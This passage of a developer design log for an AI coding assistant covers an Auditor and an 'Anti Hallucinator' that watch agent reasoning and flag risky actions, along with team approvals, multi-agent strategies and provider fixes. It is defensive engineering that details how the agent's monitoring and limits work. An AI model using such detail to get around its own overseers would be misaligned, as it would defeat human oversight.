  `columnsPopup` (hidden columns in localStorage per monitor). `scrollToRow` replaced `drawUntilRow`; History's past
  table still draws in `ROW_CHUNK`s. Checked in headless Edge screenshots as well as jsdom.
- **JetBrains follows the IDE theme**: `tellTheme` (on load end and `LafManagerListener`) calls the page's
  `__lightCodeIdeTheme`; the client's `applyTheme` uses it when the saved theme is "system".

## 12ap. The Auditor and the Anti Hallucinator (VS Code 0.200.0, host 0.175.0, Fire Code 0.73.0)

Asked for together, under Settings → Project: an **Auditor** that taps into the agent (thought process included),
records everything to a file and to a user-dedicated OpenSearch index, and notifies on anything dangerous that is not
allowed (Windows notification in Fire Code); and an **Anti Hallucinator** that watches the thought process and keeps
the agent focused and truthful. Each with its own model, **as a separate process with its own context, in Rust**,
handing off to a new process at the context limit. The user's choices when asked: **Rust makes the model calls**
(invariant 2's third exception, above) and **notes at the next step** rather than a verdict before every tool call.
Then, mid-build: **tools for agents to read the audit record later** (`read_audit_log`). `packages/core/src/observers/`.

- **Recording does not depend on any model.** `ObserverHub` (one per bridge) writes the journal itself and runs the
  danger checks itself (`dangerSignals`, deterministic, by Light Code's own refusal wording: risky-command match on an
  *approved* command, an approved write outside the workspace, `Access to "…" is denied`, `resolves outside the
  workspace root`, `is not available in … mode`). A denial the user made is recorded, not announced. Notifications are
  the second caller of `desktopNotify` (after `notify`), else `ui.showWarning`; a run within 20 s becomes one notice.
- **Events come from the loop's callbacks, never the model's description** (invariant 8's habit): `onApproval` carries
  the literal preview the gate was given; `onToolRefused` reports calls that never reached a tool. Reasoning and text
  are reported when a step closes (at its tool call, or the end), exactly one `turnEnd` per turn. Capped once
  (`capEvent`) and redacted with the known secret values before anything is written or sent to an observer.
- **The journal**: `<storageDir>/audit/<folder from the case-folded workspace path>/<day>__<session>.jsonl` - one
  writer per file (the usage-queue lesson), outside the repository, whole day files pruned past
  `observers.auditor.retentionDays` (90). The **index** is `light-code-audit-<owner slug>`, `_bulk` `create` under ids
  derived from the record (a retry adds nothing), `dynamic: false` with the record in an unindexed `payload` - a
  writer of its own (`AuditIndex`), never `OpenSearchClient`. Index failures queue (2,000) and retry; the journal is
  the source of truth.
- **The process** (`observer.rs`, a long-running mode of `fire-fs`, so it exists wherever the helper does): JSON lines
  both ways - `start`, `event`, `flush`, `auth`/`needAuth`, `stop`; out `ready`, `result`, `usage`, `error`, `handoff`.
  Non-streaming calls for OpenAI (`/chat/completions`), Anthropic (`/messages`, `anthropic-version`) and Gemini
  (`:generateContent`); Copilot (`vscode-lm`) is refused, it exists only inside VS Code. The guard reviews at every
  step boundary, the auditor in batches (turn end, 12 events, or 30 s). A failed call keeps its events and backs off
  (15 s doubling to 10 min); a 401 asks the host once more with `force` (strategy refresh), then reports.
  Encrypted PEM keys are decrypted host-side; a PFX client certificate cannot be presented and is said so.
- **The handoff never needs a call at the limit** (the user asked whether a separate process was needed for it). Every
  reply carries `state`, the observer's running notes; `ObserverAgent` keeps the latest and the last ten findings.
  Past 70% of the window the process emits `handoff` (state + unreviewed events) and exits; the supervisor starts the
  next with that in its system prompt and sends the pending events first. Events sent between `handoff` and the new
  process wait in a buffer (the old one reads nothing more). A crash is the same path from the last state seen.
  Five starts in ten minutes: stopped, said so. `watch.test.ts` drives the real binary against a loopback model:
  request shape, per-call auth, the 401 retry, the handoff to a second process with a fresh context.
- **A note is never the user's words.** It joins the conversation as a user-role message after the user's own queued
  messages, through `drainObserverNotes` - which, unlike `drainQueuedMessages`, **does not reset the step budget**
  (an automatic reviewer that could would keep a turn running for ever; `stepBudget.test.ts`). It starts with
  `OBSERVER_NOTE_PREFIX`, and `isObserverNote` is checked everywhere "what the user typed" is decided: the
  `http_request` host rule (`userText`/`lastUserText` in the bridge - a note naming a host must not authorise it),
  compaction's verbatim user messages, handoff facts, and the transcript, which renders it as `observerNote`.
- **Settings**: `observers` (`auditor`: enabled, profileId, recordReasoning, notify, opensearch, storeId,
  retentionDays; `antiHallucination`: enabled, profileId). **User-scope only** (a repository could switch auditing
  off or send every step to its own profile) and per project (`OVERRIDABLE_KEYS`, saved with `saveForWorkspace`);
  share section `observers`, imported into the open project like `project`. Applied on every settings load
  (`applyObserverSettings`, keyed so nothing restarts unless the settings or the profile changed). Observers keep
  their own auth-strategy cache by profile - the chat's is one slot, and sharing it would drop the chat's token.
- `read_audit_log` (read group, offload family "Audit record") is registered when the Auditor is on or a journal
  exists; summary or flat rows, local journal or the user's index.
- **The Node host now carries the slim helper too** (`dist/bin/fire-fs.exe`, asked for: "at least let the Windows
  Light Code have Rust tools"), used on Windows when Fire Code's is not found; the npm smoke test checks it answers
  with `watch`. `--export-pkg` still copies the bundle alone, without it.
- **Every agent, not only the chat's** (VS Code 0.277.0, host 0.257.0, Fire Code 0.160.0; asked for: "taps into all agent
  works, including agentic workspace work and agentic monitoring work"). `ObservedEvent.agent` labels who: specialists and
  sub-agents (`consultAgentNow` records question + answer; `runConsultTool`'s `observe` records toolCall/approval/
  toolResult, both the Rust and in-process paths), the monitoring agent (`alertAgentDecide` runs with
  `observedTurnEvents(who)`, its decisions as a `behind` and the decision model's confirmations labelled through
  `askDecisionModel`'s `agent`), monitor checks (executor `fetch`, now carrying `monitor`), explain/triage, and the
  agentic workspace (`agenticNote`: poll only when the queue or a PR changed, assess, work, resolve, messages, verify). The
  hub never sends an `agent` event to the Anti Hallucinator; `rolesReport` puts them on the timeline by name and does not
  count them as requests. They are recorded by the hub of the host that ran them, so monitoring needs the Auditor on in
  the executor's codebase.
- **The index or alias is chosen** (`auditor.indexName`, blank = `light-code-audit-<user>`; `auditor.storeId` now in the
  panel): `ui/settings/IndexPicker.tsx` reuses `requestReadOnlySkillIndexes`, whose answer now carries `aliases` (OpenSearch
  writer `listNames`). `AuditIndex.ensureIndex` HEADs first - PUT over an alias name is refused - and an alias with no
  write index names `is_write_index`.
- **The Auditor is on by default, with the chat's model** (VS Code 0.284.0, host 0.264.0, Fire Code 0.172.0, Fire Open
  Code 0.3.48; asked for in those words). `observers/auditorSettings.ts` owns every default, for the bridge and the
  panel: never read `auditor.enabled` directly. No `profileId` = the active profile (Fire Open Code: `openCode`),
  followed when it changes; `review: false` = record only. A stored `enabled: false` stays off. **By default nothing
  goes to OpenSearch**: only `enabled: true` stored, or `opensearch: true`, writes the index - a search connection is
  often a shared cluster and the record holds whole chats. The default skips hosts with no project folder, the monitor
  executor and the preparer (background work would cost model calls); an explicit on covers them. The Anti Hallucinator
  is unchanged. `apps/host/src/auditorDefault.test.ts`.
- **Not verified against a live gateway** - against a loopback stand-in model and the real binary only. A team
  member's machine reading another's index is not offered: the index is the user's own.
- **`watch` and `agent` use whichever helper has them** (`helperWith` in the bridge, VS Code 0.283.0, host 0.263.0;
  asked for: auditing must work without Fire Code). The main helper (`fastFs`) is Fire Code's when installed, and an
  older Fire Code's lacks `watch`, which switched reviewing off; the carried copy (`windowsHelper`) is asked second.
  `apps/host/src/observerHelper.test.ts` stands in an old helper with Node; it fails on the old bridge.

## 12aq. Team admins, owners and owners' approval (VS Code 0.200.0, host 0.175.0, Fire Code 0.73.0)

Asked for in the same session: a field under Settings → Project naming team admins - "whoever first adds the user id
for the admin becomes an admin", visible to the whole team, read-only for non-admins - and owners: whoever creates a
skill or tool owns it, anyone else's change goes back for the owner's (or an admin's) approval, and a tab of pending
reviews with how long each has waited, for admins. The user's choices: **OpenSearch** holds it; **Windows user ids,
never names** (authors as recorded); and, corrected mid-build, **until approved everybody - the editor included -
uses the approved version**. `packages/core/src/team/admins.ts`.

- **One index per project**: `light-code-team-<project slug>` on the active OpenSearch connection (else the first).
  Documents `admins`, `owner:<kind>:<name>`, `review:<uuid>`; `dynamic: false`, content in an unindexed `payload`.
- **Many writers, one answer**: the first admin list is `_create`d (a racer gets 409 and is shown the winner's);
  later changes need an admin and `if_seq_no` (a stale edit is refused, not merged). Owners are `_create`d once - from
  the file's author label the first time a non-owner touches it, or the writer on a save that needed no review - so
  editing the `author:` line does not move ownership. A decision is claimed with `if_seq_no` before publishing (two
  approvers cannot both publish); a publish that fails marks the review rejected with the reason.
- **The check sits in the write tools, before anything is written** (`teamReview` on `SkillToolContext` and
  `PythonToolContext`, beside the shared server's `submitForReview`): `needed(name)` answers with the owner and the
  current text wherever the item is loaded from, and the change is labelled against that text (version + 1) and
  submitted instead of written. Personal items are never checked. A skill change adding pictures or files is refused
  for now (the review carries text). **Delete everywhere** is refused to a non-owner too. With no admins, nothing
  changes - the feature is off until a list exists.
- **Publishing an approval** goes through the paths a save takes: `writeTeamMonitorSkill` (bucket upload or team
  repository commit) for skills, else the project folder; tools are written in place and uploaded to their bucket
  mirror. Colleagues get it at their next sync; a tool's code is still approved once per machine (§13).
- **Windows user id** = `os.userInfo().username`, lower case, domain dropped (`windowsUserId`, `normaliseUserId`).
  Not `identity.owner`, which anyone can type. Authors are compared lower case; a label holding a display name
  matches nobody, so only admins can approve changes to it.
- **UI**: `TeamAdminsSection` in the Project tab (read-only unless `mayEditAdmins`, warns when your own id is left
  out), and the **Team reviews** tab (`teamReviews`), shown when the host says `showTab` (admins, or an owner with a
  pending decision): waiting time, the diff (Approve is enabled only once it is shown), approve/reject with reason,
  and the last 30 days decided. Messages `requestTeam`, `saveTeamAdmins`, `decideTeamReview`; `team`, `teamResult`.
- **These are Light Code's checks, not access control** - anyone with write access to the cluster, bucket or
  repository can change files by hand, and the handbook says so. `admins.test.ts` runs the store against a stand-in
  OpenSearch that enforces create-once and `if_seq_no`; `ownedWrites.test.ts` pins that nothing is written.
  **Not verified against a live cluster.**

## 12ar. Strategies, and each specialist in its own process (VS Code 0.201.0, host 0.176.0, Fire Code 0.74.0)

Asked for: a **Strategy** button in Agent team mode opening a window to draw a flow chart of how the main agent
uses its specialists - each node an agent role, connectors between them, back-and-forth connectors with a maximum
number of rounds or "until a condition is satisfied" (the tester/programmer case); the main agent planning so the
plan "satisfies the strategy completely"; a role markable read-only; and **each specialist in its own Rust
process with its own context, handing off its key points by itself near the limit, the main agent's context
holding none of it** - in any mode, Auto included. The user's choices: specialists keep their tools (run by Light
Code, approved by the user, the prompt naming who asks); Claude CLI and Copilot roles keep their own sessions;
strategies are saved to a library and each chat uses one or none.

- **The model** (`strategy/strategy.ts`): nodes (role, position, `readOnly`, `instructions`) and edges (`from`, `to`,
  `twoWay`, `maxRounds`, `until`, label); a two-way edge means `from` works and `to` judges. Library in config
  `strategies` (user-scope only, share section `strategies`); the chat's strategy and its loop progress are saved
  on the task beside the plan, restored with it, cleared by a new chat.
- **Guided vs enforced.** The order is guided: `describeStrategy` goes into the system prompt (Agent team mode
  only, just before the plan) with the instruction to propose an `update_plan` that carries out every step. The
  loops are enforced in `consultAgent`, from consultations that ran (never from what the agent says): the judging
  role is asked for a `CONDITION: MET` / `NOT MET - why` line (`readVerdict`), a round is the worker then the
  judge, a return to the worker past `maxRounds` (default 10 with only a condition) is refused, and every answer in
  a loop comes back with where it stands. A read-only step gets `canWrite: false` and no librarian `write_skill`.
- **Each specialist in its own process** (`fire-fs agent`, `role_agent.rs`; supervisor `agents/roleProcess.ts`),
  for a role on an OpenAI/Anthropic/Gemini profile wherever the helper has `agent`; otherwise the in-process
  `runConsultation` as before. The process holds the conversation for the chat (one per role, stopped on a new or
  restored chat - a specialist remembering another chat would leak context between them), tool calls in each
  wire's own shape (host-converted with `toOpenAITools` and siblings; Gemini's id-less calls get made-up ids), and
  `tool_choice: none` at the step cap rather than dropping the tools (Anthropic needs them declared once used).
  **Tool calls come back to the host** (`needTool`) and run through `runConsultTool` - lifted out of
  `runConsultation` so both paths share one rule: reads free, everything else through the approval gate, which now
  carries `requestedBy` so the prompt says which specialist asks.
- **The handoff, by itself**: after an answer past 70% of the window it asks its own model for key points (tools
  forbidden) while there is room, clears its conversation and continues with them in its instructions - the same
  process. If that fails, its last answers stand in. The supervisor keeps the key points, so a crashed process,
  or one replaced because its tools changed (a step made read-only), starts from them.
- **The prompt split**: the role, preamble and briefing become the process's instructions once; each consultation
  sends only the question (and strategy notes) - otherwise the briefing would be repeated into its own context on
  every question.
- **The window** (`ui/StrategyEditor.tsx`): click a role to add it, drag to move, drag from a step's dot to another
  to connect (drawn back the other way: a back-and-forth), inspector on the right, Delete removes the selection,
  Esc closes; the library select, Save, Save and use, Stop using, Delete. Loop rounds are drawn on the connectors.
- **Instructions per step** (asked for: a small button beside each node): the ✎ on a step opens its
  `instructions`, sent to that specialist with every question asked under the strategy (`beforeConsult`); a step
  with none is described to the main agent as "yours to plan" - the user's words: "if not given, master agent can
  come with relevant plan according to strategy".
- **Parallel boxes** (asked for: steps in a box "should be executed parallely with a rust process"):
  `groups` on the strategy, a step's `group` set by the window from where it is dropped (`withMembership`). The
  strategy text tells the agent to consult a box's steps in ONE `ask_agents` call (`tools/askAgent.ts`, 2-6
  requests through the same `consult` as `ask_agent`, run with `Promise.all`; each specialist is its own process,
  so they really run at once). A role twice in one box is a problem (one process answers one question at a time).
  **Approvals from specialists are queued** (`agentApprovalQueue`): the panel shows one approval at a time, and
  two parallel requests would otherwise replace each other on screen.
- **Contracts and the exchange log** (asked for: "data structure and data contract agreed between agents ... see
  what was agreed ... why it goes back and forth, at least master agent to explain"): a connector's `contract` is
  told to both ends (`beforeConsult`: the sender's answer must contain it; the receiver is told what it gets and to
  name what is missing). Every consultation under the strategy - question, answer, loop round and verdict,
  parallel or refused - is a `StrategyExchange`, saved with the chat (last 200), shown in the window per selected
  step or connector, and readable by the main agent with `strategy_history` (registered while a strategy is in
  use), so it explains from the record. "Ask the agent why" puts that question in the message box.
- **What is running** (asked for: "an option to view which part of strategy is currently being executed"): the
  bridge marks the role being consulted (`strategyRunning`) and the last to answer, sent as `current`; the window
  glows that step (moving while it works), its "Now" panel names it with each loop's round and verdict, and the
  header button reads "Strategy: name · Tester…" while a specialist works.
- `roleProcess.test.ts` drives the real binary against a loopback model: a tool call run by the host, the context
  kept across questions, the handoff with a fresh conversation in the same process, the step cap. **Not verified
  against a live gateway, nor the window's dragging in a real webview** (jsdom has no layout).
- **The Strategy window as an editor tab** (VS Code, asked for: "in the code editor place"): `HostUi.openStrategyWindow`
  → command `lightCode.openStrategy` → `StrategyPanel` (`chatViewProvider.ts`), the same webview bundle started with
  `data-view="strategy"` (`main.tsx`), on the same bridge through `WebviewTransport.attachExtra` (extra webviews get
  every message and their messages reach the bridge like the panel's). Capability `strategyInEditor`; elsewhere the
  window opens over the panel. Its "Ask the agent why" posts `askInChat`, which the bridge turns into
  `prefillComposer` and reveals the panel.
- **Agent team mode needs any specialist, not the expert** (asked for): `Mode.requiresExpert` now means "a role is
  assigned", read in the picker from the `agents` roles (`teamAvailable`). The bridge's team guidance never
  needed the expert; only the picker did.
- **Connecting by clicks** (reported: "i dont know how to add steps and connectors"): a step's **Connect to...**
  then a click on the other step, beside the drag from its dot; the empty chart lists the steps.
- **The strategy reaches the agent in every mode** (reported: "why chat agent doesnt know about the strategy"): it
  was Agent team only, and the Strategy button now shows in every mode once a specialist is assigned. Two wiring
  faults found at the same time: **a scheduled run cleared the chat's plan and strategy** (`startNewTask`) and
  restored only the conversation - every scheduled job silently stripped both from the chat it set aside; and **New
  chat with handoff** dropped the strategy of the work it continues. `strategy/wiring.test.ts` reads the bridge for
  all three. With nothing selected, the window lists every connector's contract.
- **End to end** (`apps/host/src/strategyEndToEnd.test.ts`, asked for: "make sure application of strategy is working
  end to end fine"): a running host and one loopback model playing the main agent (`main`, streamed, scripted) and
  the specialists (`spec`). It sets the strategy with the window's own message, then checks the prompt (contract,
  loop rules, a step's instructions), what each specialist is told, rounds counted and the third refused before any
  model sees it, `strategy_history`, the window's exchanges, reopening from history, and that the main agent's
  context never holds a specialist's - once in-process, once with real `fire-fs agent` processes (own context
  checked). **It found two faults**: `parseTask` (`platform/node/taskStore.ts`) rebuilt a task from seven fields, so
  **every chat reopened from history had lost its plan and its strategy** (the plan since the plan existed - "the
  plan comes back with the chat" was never true from disk); it now keeps every field and validates the steering
  ones. And the exchange log recorded the specialist's question with the strategy's notes to it, which
  `strategy_history` then handed to the main agent; it records what the main agent asked.
- **Checked contracts** (asked for: "will there be any data contract between agents?" - then "implement everything"):
  an edge's `requires` (up to 10 items) is told to the sender with one format, "Item: ...", and after the answer
  `contractCheck`/`missingItems` read it - a line starting with the item and a colon or dash with text after it, or a
  heading with content below; deterministic, no model asked. Missing items are asked of the same specialist again
  (`askForMissing`, carrying its answer for one without memory), `MAX_CONTRACT_RETRIES` = 2, inside the same
  consultation (one round, one exchange). The main agent is told only when a hand-over is incomplete or took asking
  again; the exchange carries `contracts` (required, missing, askedAgain), shown in the window.
- **Agent-proposed contracts**: `set_strategy_contracts` (`strategy/contractsTool.ts`), `edit` group, in
  `ALWAYS_ASK_TOOLS` and `NEVER_AVAILABLE_TO_SCHEDULES` (the plan's reasoning: a run rewriting what it is checked
  against is bound by nothing). A connector is named by its two roles (either way round for a back-and-forth); the
  preview lists every before → after; it changes the chat's copy only. Registered while a strategy is in use; the
  strategy text tells the agent to propose contracts for connectors without one before starting.
- Help: the `strategies` topic is the how-to; `topics.test.ts` routes the questions people ask about it there.
- Observers' instructions are editable too (`observers.<role>.prompt`; the reply format and running-notes rule
  are always appended, so an edit cannot break parsing or the handoff).

## 12as. Gemini through an OpenAI-compatible gateway, hub reconnection, handoffs that continue (VS Code 0.207.0, host 0.182.0, Fire Code 0.80.0)

Asked for together. Gemini (4, at the office, through an OpenAI-compatible endpoint) "more powerful", with the user's
condition stated twice: **nothing may change for Qwen (qwen3-32b, vLLM) on the same wire format.**

- **Everything Gemini-specific is behind `isGeminiModel(model, baseUrl)`** (`providers/geminiCompat.ts`: "gemini"
  anywhere in the id, or Google's host). `geminiCompat.test.ts` ends with a Qwen block pinning the request byte for
  byte (tools via `toOpenAITools`, no `extra_content`, no `extra_body`, `<think>` split, `<thought>` left alone).
  **The one change that reaches Qwen**: tool calls a stream made but never announced with
  `finish_reason: "tool_calls"` are yielded at `[DONE]`/end (`unannouncedToolCalls`) - they were dropped. And the loop
  says in the tool result when extra calls in one message were not run (`extraCalls`) - only when there were extras.
- **Thought signatures** (`ToolCall.signature`): Gemini 3 and later refuse a request whose earlier calls come back
  without them (HTTP 400). OpenAI-compatible: `extra_content.google.thought_signature` on the tool call, both ways.
  Native: `thoughtSignature` on the functionCall part. Kept with the conversation (tasks are saved whole). A call with
  none gets `skip_thought_signature_validator` (Google's documented placeholder) unless the id says Gemini 1.x/2.x
  (`requiresSignature`) - so an unversioned gateway alias is treated as needing them. **Gemini 4's own rules were not
  public when this was written**; the family's are assumed.
- **Schemas** (`toGeminiCompatTools`, used by both Gemini adapters): refused keywords dropped but their meaning written
  into the description ("Default: 10. Minimum 1."); `$ref` inlined; `allOf` merged; null unions become `nullable`;
  enum unions merged; number enums offered as strings and turned back (`Reshaped.kind: 'number'`); **a free-form
  object** (no declared properties - `call_tool`'s `arguments`, Jira `fields`, dataframe `rows`) is offered as JSON
  text and parsed back before the tool sees it (`restoreArguments`, by path, `[]` for array items). The old
  `toGeminiTools` pruning left such objects empty, which Gemini refuses - `call_tool` could not have worked.
  `geminiCompat.test.ts` converts **every tool core defines** (133) and fails on anything Gemini refuses, and fails on
  any tool parameter without a description (16 tools lacked some; all described now).
- **Streams**: missing call ids synthesised, parallel calls without `index` kept apart (Gemini only).
- **Thoughts**: with Thinking on, `extra_body.google.thinking_config.include_thoughts`, and `<thought>` tags routed to
  the reasoning trace (`ThinkTagSplitter('thought')`). Refused by a gateway: asked again without, remembered per
  base URL (the `stream_options` pattern).
- **Prompt**: `agent/modelGuidance.ts` adds a short section for Gemini only (function calling only, one call per
  reply, exact parameter names, JSON-text parameters, do it in the same reply, SEARCH text without line numbers).
  Fixed per session, so the cached prefix is stable.
- **Agent team specialists on a Gemini profile run in-process**, not in `fire-fs agent`: the Rust process does not
  carry signatures. Observers (Auditor, Anti Hallucinator) make no tool calls and stay in Rust.
- **Not verified against a live Gemini** - against the documented wire shapes only.

**JupyterHub agents stopped until restarted** (reported). `jupyter/kernel.ts` treated a dropped kernel WebSocket as a
lost kernel: the run ended, and the next started a new kernel. Now: a drop reconnects to the **same kernel** (hub asked
whether it is alive, `kernelState`), with `session_id` on the channel URL so Jupyter Server replays what it buffered
and a cut-off run finishes; if it kept nothing, the kernel going idle twice ends the run as `OutputLost` rather than
waiting for the timeout; a half-open channel is found by a control-channel `kernel_info_request` heartbeat during runs;
about a minute of retries before `ConnectionLost` (state kept). `JupyterClient.call` has a deadline (two minutes,
20 s for kernel status/interrupt/shutdown, 90 s for a start) - a quiet connection hung the agent forever - and a
**stopped server (424/503) is started** through the hub API (`/hub/api/users/<user>/server`, or `servers/<name>`),
polled until ready, and the call retried once; a token that may not start servers gets the old message.
`reconnect.test.ts` drives a fake hub that cuts the channel; 5 of its 8 tests fail on the old kernel code.
**Not verified against a live hub**, nor the replay against a real Jupyter Server.

**A handoff carries on by itself** (asked for). `handleHandoff` no longer adds the note to the conversation; it shows
it (`taskRestored`) and sends it through `startUserTurn` - the sendMessage path, extracted - so approvals, the step cap
and saving apply. `handoffProgress` `done` carries `continuing: true` and the panel shows the turn running.
`apps/host/src/handoff.test.ts` checks the model is asked to continue with exactly one user message, the handoff.

**Monitoring "Start a chat" opened empty** (reported again after 0.75.0's fix of the message shape). The chat page
posts `ready` to Fire Code when its script runs, but the app mounts only after the page connects - for a new chat,
after its agent starts - so the alert text arrived with nothing listening. `apps/host/src/client/appInbox.ts` holds
messages for the app until one more listener has subscribed than before render (`transport.listenerCount()`).
**Not verified in a running Fire Code window.**

## 12at. Agents asking each other, and another codebase's hub kernel (VS Code 0.208.0, host 0.183.0, Fire Code 0.81.0, JetBrains 0.4.65)

**`hub_inspect` / `hub_run` take `hub`** (asked: can codebase 1's agent read about the libraries on codebase 2's named
server?). Files were already readable (`hub_browse`). `OtherHub` in `jupyter/tools.ts`: each sibling hub gets a
`KernelSession` of this session's own, started on first use and disposed with the session - the other codebase's chat
and kernel are never touched. There, `code` and `shell` (cwd a folder on that server, `..` refused); `file` is refused
(it is a local workspace script). A codebase with no hub of its own gets `hub_run`/`hub_inspect` only, `hub` required.
The approval names the server. `otherHubs.test.ts`.

**One codebase's agent asks another's** (asked: "agent from one code base can talk to another agent ... to get help or
do certain things"). `agents/codebaseAgents.ts` (core), `controlChannel.ts` `agents()` (host), `agents.rs` (Fire Code).
- **Over the control line Fire Code already has to each host**, never a socket: host → `agentAsk` / `agentDone`
  (`light-code-monitor:` stdout lines, the same prefix monitoring uses - `monitor_line` hands agent lines to
  `agent_line` first), Fire Code → `agentTask` / `agentReply` (stdin). A task for a tab whose host is not up yet is
  queued and sent at its `Url` event; the host queues tasks until the session registers its handler.
- **A visible tab, not a hidden consultation**: Fire Code opens a new chat on the target codebase ("From <asker>:
  <first line>") with `new_chat_with(..., focus: false)` - it starts without taking the screen - and the request becomes
  that chat's first message, run through `startUserTurn` (the typed-message path), so **its approvals are asked in its
  own tab**. The other agent may change its codebase; a change made out of sight and approved elsewhere is what
  invariant 8 rules out. `hostTurnStarted` makes the panel show it running.
- **The answer** (`answerFromConversation`): the `attempt_completion` result, else the `ask_followup_question` it
  stopped on (the asker is told it waits for the user in that tab), else its last text. `agentDone` is accepted only
  from the tab the task was given to. A target host that exits answers "stopped before it answered"; an asker that
  exits has its asks dropped.
- **An answered tab archives itself** (asked for: "silently archive it once done"): `agents.answered`, handled on the
  3-second tick three seconds after the answer (so the chat has saved), through `close_chat` - the Close button's own
  code, moved out of the command handler. Kept when it stopped to ask the user (`agentDone.waiting`), failed, is the
  tab on screen (archived once you leave it, given up after a day), or has been carried on in (agent not idle).
- **Bounded**: `depth` travels with each ask (`workingForDepth` in the bridge), refused past `MAX_DEPTH` (3) in core and
  in Rust; `ask_codebase_agent` is `command` (approved, with the literal request) and in
  `NEVER_AVAILABLE_TO_SCHEDULES` (nobody to approve the other side at 3am). Waits up to `timeoutMinutes` (30, max
  120); Stop or the timeout leave the other agent working and say so.
- `apps/host/src/codebaseAgents.test.ts` runs two real hosts and a relay doing Fire Code's routing: approve the ask,
  the other host starts by itself with the request, its attempt_completion comes back as the tool result.
  **Not verified in a running Fire Code window** - the Rust routing is compiled, not driven.

**Compact tables and pictures in a wide window** (VS Code 0.209.0, host 0.184.0, Fire Code 0.82.0; reported: users kept
to VS Code to avoid Fire Code's widened tables). Markdown tables are `width: auto` (were `100%` of the reply); a chart or
diagram with no `size` is drawn `large` (`DEFAULT_DISPLAY_SIZE`, was `full`). Text is unchanged - it already uses the
reply's full width. The narrow VS Code panel looks the same either way.

## 12au. Excel charts and pivot tables, the Files button, resuming after a crash, DevOps setup (VS Code 0.211.0, host 0.186.0, Fire Code 0.84.0)

Asked for together.

- **`excel_chart` and `excel_pivot_table`** (`tools/excelCharts.ts`, worker `Invoke-ExcelChart` / `Invoke-ExcelPivot` /
  `Invoke-ExcelRangeShape`). Named actions, as `excel_sheets` (chart: list/create/update/delete/picture; pivot:
  list/create/read/refresh/delete). Types and summaries cross as **names**, mapped to Excel constants in the worker
  (`$script:ChartTypes`, `PivotFunctions`); a test holds the TypeScript enums to the worker's tables. The preview reads
  the data block live through the same `Get-DataRange` the create uses (headings listed, an unknown pivot field
  flagged). Results carry each series' SERIES formula (what is really plotted) and the pivot's numbers; `picture`
  exports a PNG returned as a tool image. Both `edit`, `ALWAYS_ASK_TOOLS`, `NEVER_AVAILABLE_TO_SCHEDULES`, nothing saved.
  A failed create removes what it made (chart, pivot, added sheet) - a busy Excel retries the whole request.
  **Verified against a real Excel 16 in a private hidden instance** (scratch workbook, never the user's), which found
  three things reading could not: **a `Range` returned bare from a PowerShell function is unrolled into its cells**
  (return `,$range`); pivot field collections must be **called** (`RowFields()`), read as properties they are empty;
  and a combo chart reports type -4111 (`combo`).
- **The Files button** (`ui/ArtifactsButton.tsx`, `artifacts/artifacts.ts`, messages `requestArtifacts` /
  `describeArtifact` / `openArtifact`), for folders with no git. Two facts kept apart: **written by the agent**, read
  from this chat's tool calls (file tools, Excel create/save, transfer, archive create; `call_tool` unwrapped; with the
  `why`), and **changed since the chat started** (mtime - catches shell and script output). Walk via `walkFiles`
  (.gitignore honoured) minus hidden folders and environments; newest 400 plus every agent-written file; a one-line
  summary from the first 4 KB of small text files. Details on demand through `confine` and the deny list. Open/reveal are
  `HostUi.openWithDefaultApp` / `revealInFolder` (VS Code: `openExternal`, `revealFileInOS`; local Node host and Fire
  Code: `platform/node/openWith.ts`, explorer.exe with the path as an argument); absent on `--server`, and the panel then
  shows neither. Text and code open in the editor where there is one.
- **Resuming after a crash** (`agent/resume.ts`). `Task.turnRunning` is saved with every mid-turn save and cleared by
  the end-of-turn save (`turnInFlight`, not `userTurnRunning`, which is still true when that save runs). Fire Code sets
  `Runtime.crashed` on an unexpected exit and its next start passes `--resume-interrupted`
  (`HostServices.resumeInterrupted`, never with `--server`); the host then waits for the MCP servers (`mcpStarted`) and
  starts a turn with `RESUME_PROMPT` (shown, `hostTurnStarted`). The unanswered tool call is answered by
  `repairUnansweredToolCalls` as on every request. **Only after a crash**: a chat stopped on purpose or reopened from
  History waits (opening one by hand clears the mark on disk). **At most three in a row** (`Task.crashResumes`, reset when
  a turn finishes). `apps/host/src/resumeInterrupted.test.ts` drives two real hosts over one data folder.
- **`devops_setup`** (`tools/devopsSetup.ts`). The rule that shapes it: **secrets never pass through the model.** The
  assistant proposes the ordinary settings (approved as shown); after approval the tool asks for the token, password or
  client secret in a form whose fields are `secret` (a password box), and stores them. `FormField.secret` is new: the
  panel renders a password input, and `ask_user_form` returns only "(entered - not shown)" for one (`withoutSecrets`).
  Derived values are built host-side: `basicHeaderValue` makes `Basic <base64(user:password)>` (or the base64 alone, or
  plain) for AutoSys behind a gateway (`gatewayWithHeaderValue`), and only that value is stored. Saves through
  `saveAtlassianSettings` and tests through `testAtlassian` - split out of the panel's handlers, which now call them -
  so a setup and a panel save cannot differ. Credential-looking keys in `settings` are refused. `edit`, always asks,
  never scheduled, absent on `--server` (`HostServices.sharedServer`). **Not verified against a live Jira or AutoSys.**

## 12av. Folders in `@`, a quick first reply, a slow network, moving a setup (VS Code 0.212.0, host 0.187.0, Fire Code 0.85.0, fire-fs 1.3.0)

Asked for together, from real use.

- **`@` matches folder names** (`context/mentionSearch.ts`). A file index matches file names only, so `@reports`
  never found what sits in `reports/`. `findFiles` has a third mode, `folders`: VS Code asks for `**/*seg*/**` and
  recovers the folders (`foldersOf`, `findFiles` returns files only), the Node walk collects directories, and fire-fs
  `names` takes `folders: true` - **and echoes it**, so the host uses the helper's answer only when the helper
  understood (an older one ignores the flag and returns files). Folders are offered as `folder/`, ranked by their own
  name like files; the best two have their files listed; a file inside a matching folder ranks after name matches
  (`rank` 3.25-3.75). A typed path (`src/abc/`) searches inside that folder first (`root`, confined: a path above the
  base is never searched), and VS Code now honours `root` with a `RelativePattern`. Choosing a folder keeps the picker
  open (`opensInside`, as `name:` does) unless its path has a space (it is quoted, and typing on would land outside).
- **The first reply waited for everything in turn.** `handleSendMessage` awaited the window probe (up to 10 s), the
  expert check, skills, codebase instructions, MCP, then Python's setup (uv, venv, worker, loading every tool) one
  after another, and only MCP was started when the panel opened. Now a **warm-up** at bridge construction (beside
  `mcpStarted`) runs secrets, skills, Python, the git check, the expert check, the gateway token
  (`resolveHeaders`, which also opens the pooled connection) and the window probe; the send path starts its own copies
  with `early()` and awaits each where it is used. **`configurePython` serialises every `python.configure`** (two at
  once could start two workers) - call it, never `python.configure`, in the bridge. `gitAvailable()` caches the git
  check (a process start every turn). The OpenSearch index list for the search tool's description is cached five
  minutes and capped at five seconds (`indexNamesFor`). **Not measured in the office**; the cause was found by reading.
- **A slow network failed at once, and was never retried.** Two causes. (1) `describeTlsError` turned transport
